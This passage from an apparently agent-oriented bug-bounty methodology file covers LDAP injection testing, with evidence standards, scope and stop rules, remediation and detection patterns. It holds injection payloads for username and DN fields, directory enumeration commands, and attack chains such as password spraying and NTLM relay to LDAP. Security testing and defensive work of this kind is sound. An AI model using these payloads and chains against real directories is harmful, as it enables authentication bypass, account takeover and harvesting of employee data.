| `*)(memberOf:1.2.840.113556.1.4.1941:=cn=Domain Admins,cn=Users,dc=example,dc=com)` | username | Nested-group matching rule |
| `cn=alice,ou=people,dc=example,dc=com` | DN field | Baseline DN |
| `cn=alice,ou=people,dc=example,dc=com,ou=admins` | DN field | Appended RDN |
| `cn=alice,ou=admins,ou=people,dc=example,dc=com` | DN field | Replaced RDN |
| `cn=alice+uid=admin,ou=people,dc=example,dc=com` | DN field | Multi-valued RDN |
| `alice\2a` | username | Escaped asterisk control |
| `alice%2a` / `alice%252a` | username | Decode order |
| `alice\28\29\2a\5c` | username | All metacharacters escaped |
| `alice%00` | username | NUL truncation |
| `alice%00)(uid=*` | username | Truncation plus rewrite |

A filter that uses `&` with an attribute you control can reveal whether the attribute exists. A
filter that uses `|` can test two values at once.

## Tooling and lab

```bash
# OpenLDAP lab
docker run -d -p 389:389 osixia/openldap

# Query
ldapsearch -x -H ldap://localhost -b "dc=example,dc=com" "(uid=alice)"

# Enumerate
ldapdomaindump -u 'domain\user' -p pass dc
```

Use a lab directory with two users and a canary attribute. Test the wildcard and the filter break
against the lab before a live target, and confirm the escaped control returns the lab baseline.

## Validation

A verdict is valid only with all five:

1. **Paired control.** The injected request and a request that differs only in the injected
   fragment, which is escaped (`\2a`, `\28`, `\29`) or replaced by a literal. Same endpoint, same
   body, same headers, same cookie state.
2. **Repetition.** Three samples per branch for a status or length oracle; ten for timing. One
   difference is a lead, not a channel.
3. **Principal proof.** A cookie jar and the profile or account response that names the entry you
   became, or the JSON that carries the attribute. "Login succeeded" is not identity.
4. **Second consumer check.** If the value is stored, the later request that re-parses it is
   part of the proof, not a note.
5. **Falsifiable negative.** "Not injectable" is recorded only after the probe matrix ran with
   controls and the criterion that would change the verdict is stated (`vendor-026`).

Keep a raw HTTP transcript: `curl --trace-ascii /tmp/raw.txt` plus the response headers from a
`-D` dump. A reproducible curl is preferred over a screenshot of a browser.

## False positives

- **Wildcard search is a feature.** Many directories intentionally support `*` in employee
  search. Prove the same wildcard works from an unauthenticated context or reaches a field the
  search page should not show.
- **The first-entry bind.** A filter that becomes `(uid=*)` may bind as the first entry. If that
  entry is a service account or the test account, the finding is "unauthenticated bind", not
  "admin takeover".
- **Error-only difference.** A parser error proves reachability, not exploitability. Escaped
  input that returns the same error is the control.
- **Timing noise.** A single slow request is not a boolean oracle. Repeat and compare
  distributions.
- **Anonymous bind.** If the directory allows anonymous search, enumeration is a configuration
  finding, not injection.
- **Test-account substitution.** A bypass that logs you in as the account you already own is not
  a bypass.

## Chain to impact

- **LDAP enumeration -> password spray.** Recover valid `sAMAccountName` values, then test one
  password across accounts with lockout awareness. The chain is high impact because it converts
  read access into an account.
- **LDAP auth bypass -> admin panel.** Use the bypass on the internal admin login, then show an
  admin-only action. The second request is the proof of privilege, not the login page.
- **LDAP PII -> social engineering or extortion.** Employee attributes plus a reset flow can
  become account takeover; keep the chain explicit and do not claim the takeover without
  completing it.
- **DN injection -> privileged bind.** Only if the bind account has rights; show the resulting
  operations, not just the DN.
- **Forced authentication -> relay to LDAP.** A captured NetNTLM hash can be relayed to the
  directory only when LDAP signing and channel binding are off, and an inbound negotiate proves
  forced authentication while only the relay proves impact (`synack-055`). That chain is not an
  LDAP injection finding and does not inherit this skill's proof bar.

Impact ceiling: authentication bypass when the filter is used in a bind or a `search` that gates
a session; directory enumeration (usernames, email addresses, group membership, department,
manager, phone, and sometimes attributes such as `description`); cross-tenant lookup when one
directory serves multiple tenants and the filter does not scope the base DN; privilege discovery
through nested admin groups and service accounts. It does not reach code execution by itself.
RCE claims need a second sink: a JNDI lookup, deserialization of an LDAP attribute, or a
downstream template. Password disclosure is rare; most directories return hashes only to
administrative binds.

## Evidence bar

A triager accepts this class only with:

1. The exact request that contains the injected filter fragment, plus the encoded form actually
   sent on the wire.
2. A control request with the same endpoint and body where the fragment is escaped or replaced by
   a literal, returning the normal result.
3. Evidence that the response belongs to a different principal or reveals a directory attribute
   the caller should not see. "Login succeeded" alone is not enough if the account is the test
   account.
4. For blind enumeration, the recovered value and the oracle sequence: the exact queries,
   responses, sample counts, and the inferred `uid` or `mail`.
5. For DN injection, the resulting bind DN and the entry it resolved to.

A reproducible curl or HTTP file is preferred. If the application sets cookies on success, show
the cookie and the profile page it unlocks.

## Platform execution path

1. `chain-building` with `vulnclass="ldap-injection"` for the class skeleton and the proof bar
   before spending the round.
2. `program_intel` with `action="scope"`, `platform` (`hackerone` or `bugcrowd`) and `handle` to
   confirm the host is in scope and authentication testing is allowed; `action="detail"` when
   severity is contested.
3. `traffic_search` with `host`, `contains` (`login`, `/directory/`, `/api/bind`) and
   `body_contains` (`\2a`, `alice*`) to reuse the request that already reached the sink;
   `traffic_get` with the row `id` for the raw pair; `traffic_blob` with `hash` when the pair was
   truncated. Reuse before re-sending.
4. `obsidra_test_account` with `action="list"` then `action="plan"` then `action="register"` with
   `host` and `max_accounts=2`: one identity for the control, one for the principal you expect to
   reach. `reveal=true` only when the control needs the credential.
5. Out of band: LDAP itself has no egress primitive, so `oob_create` applies only when the chain
   makes the directory server or the application fetch a URL (JNDI lookup, attribute-driven
   SSRF). Mint one with a `purpose` and short `ttl_minutes`, embed `url` in the second-sink
   payload, then read `oob_hits` with `token`, `after_id` and `wait_seconds`. If nothing arrives,
   a blind LDAP result must come from a boolean or timing channel instead.
6. `record_fact` per verdict: `summary` is the conclusion, `detail` carries the matrix row and the
   payloads, `evidence` is the one line with the observed response, `confidence` is `observed` or
   `inferred`. Record negatives too, with the criterion that would change them.
7. `report_finding` with `vulnclass="ldap-injection"`, `name` as a title (class plus endpoint and
   parameter, at most 96 characters), `severity`, `summary`, `evidence` (control pair, identity
   proof, extraction log), `description` (root cause in deliverable prose), `impact` (the data or
   principal actually reached) and `remediation`.
8. `bind_finding_traffic` with the standalone `finding_id` returned by `report_finding` and
   `traffic_refs` roles `baseline`, `proof`, `verification` or `supporting`; then
   `get_finding_traffic` for the latest version and `update_finding_report` with the version
   actually read.
9. `honeypot_check` before a multi-account enumeration run on an unfamiliar host; `prove_goal` or
   `goal_met` only when the chain reaches another principal's data, not when an oracle moves.

## Corpus basis

Mechanisms above that come from a public write-up, with the record id in `WRITEUP-CORPUS.jsonl`:

| Id | What it establishes here |
|---|---|
| `synack-055` | Forced authentication and relay to LDAP/ADCS: relay succeeds only with signing and channel binding off, an inbound negotiate proves coercion while only the relay proves impact, and HTML injection is treated as an authentication-coercion primitive. This is the boundary between a directory-relay chain and this class. |
| `synack-017` | Authentication bypass by degenerate values: every field that selects a code path is an input, values `0`, `null`, `-1` and empty are tried because they skip a check rather than fail it, and a 302 with a large body can still carry data. Directly informs the empty username, empty password and redirect-body checks in Tests 3 and 8. |
| `vendor-002` | An identity can be parsed twice, by the application validator and by the downstream resolver. Here the app's username check and the directory's DN and alias normalization are those two parsers, which is why `uid` versus `sAMAccountName` and `cn=alice` versus `cn=alice,ou=admins` are separate probes. |
| `given-004` | A rejection is not a negative finding, but execution must not be assumed from a rejection either. This is the reason a `Bad search filter` error is recorded as parser reachability and the escaped control decides whether the metacharacter mattered. |
| `synack-014` | A server-evaluated filter grammar that is never restricted becomes a data selector; drop clauses, substitute operators, widen values, enumerate every endpoint that accepts the same parameter, and never count your own record as a leak. This is the model for attribute-assertion substitution in Test 5 and the second-consumer sweep in Test 9. |
| `vendor-026` | A deferred "probably not exploitable" is not judgement unless it states the test that would change the verdict. This is the standard a negative LDAP parameter must meet before it is recorded as done. |

## Disclosed anchors

- CWE-90: Improper Neutralization of Special Elements used in an LDAP Query.
- OWASP WSTG-INPV-06: Testing for LDAP Injection.
- OWASP LDAP Injection Prevention Cheat Sheet: escaping and least-privilege bind guidance.

No public program report with a verifiable id was available when this file was written. The probe
and proof patterns above are practitioner experience plus the corpus records named above, not a
citation to a specific bounty.

## Failure modes and stop rules

- **Escaping is correct.** `ldap_escape`, `escape_filter_chars`, or a builder turns `*` into
  `\2a`; the probe returns the control result. Stop.
- **WAF strips metacharacters.** Test the encoded form in a body field. If every form is
  normalized, the surface is not injectable through this path.
- **Bind account is unprivileged.** Filter injection may still enumerate, but attribute access is
  limited. Check what the service account can read.
- **Lockout.** Auth probes can lock the test account. Use a dedicated account and a small budget;
  two or three wrong-password probes per account, then stop.
- **Connection pooling.** A pooled bind may reuse a previous identity; a "success" can be the
  pool, not the filter. Control with a fresh session.
- **Logging and alerting.** Repeated malformed filters may trip a SIEM rule. Keep the probe count
  low and authorized.
- **Unknown host.** Run `honeypot_check` before an enumeration run that would be loud.

When not to use this file: the login is SQL-backed, OAuth-only, or checks a local file; the
username is validated against a strict allowlist before the filter; the directory client uses a
parameterized filter builder and the value is never concatenated; the only reachable directory is
a test fixture with no real principals; or the program excludes authentication testing or account
enumeration. Respect the scope even when the parser is reachable.

## Filter construction review

When source or a captured mobile client is available, the bug is usually visible:

- Find every `search(` call and trace the filter argument.
- Check whether the value is escaped with the library's helper.
- Check whether the base DN is fixed or user-controlled.
- Check whether the bind account is shared.
- Check whether anonymous bind is allowed.

A single unescaped `search` call is the finding; the rest is impact.

## Remediation and detection engineering

Remediation:

- Escape every value with the directory library's filter escaper.
- Prefer a filter builder over string concatenation.
- Use a dedicated bind account with read-only rights.
- Disable anonymous bind and limit the search base.
- Log the filter template and the bound values separately.
- Add a regression test with `*`, `)(`, and a null byte.

Detection engineering:

- A filter containing `)(`, `*)(`, or an unbalanced parenthesis.
- A bind attempt with `*` or a wildcard in the username.
- A directory error returned to an unauthenticated client.
- A search that returns more entries than the page size.
- Outbound LDAP from a web worker that normally only binds.
- A bind success for a user whose password was not checked.

Alert on the pattern, not the user agent. A scanner and an attacker use the same metacharacters.

## Case shapes

- **SSO login.** The login form builds `(uid=<user>)`; `*)(uid=*` binds as the first entry, which
  is an admin service account.
- **Employee directory.** A search page accepts `*` and returns every profile, including phone
  numbers and managers.
- **VPN portal.** The VPN uses LDAP auth and a filter built from the username; a wildcard bypasses
  the password check.
- **Multi-tenant portal.** The base DN is shared and the filter does not scope the tenant; a
  cross-tenant search returns another customer's users.
- **Password reset.** The reset lookup uses the email in a filter; a wildcard returns the first
  user and sends the reset to the attacker's address.

## Operator checklist

1. Identify the directory and the bind account.
2. Test a wildcard in the username.
3. Test a filter break and a control with the escaped form.
4. Confirm the bound identity or the data returned.
5. Record the filter, the base DN, and the entry.
6. Stop; do not enumerate the directory.

## Summary

The class is one construction defect with three positions: a value concatenated into a filter, a
DN, or an attribute assertion. Prove the parser is reachable with a wildcard, separate reach from
exploitation with an escaped control, prove the principal or the entry rather than the login
page, and write down the filter, the base DN and the resolved entry. Everything past that point
is a chain, and the chain needs its own evidence.
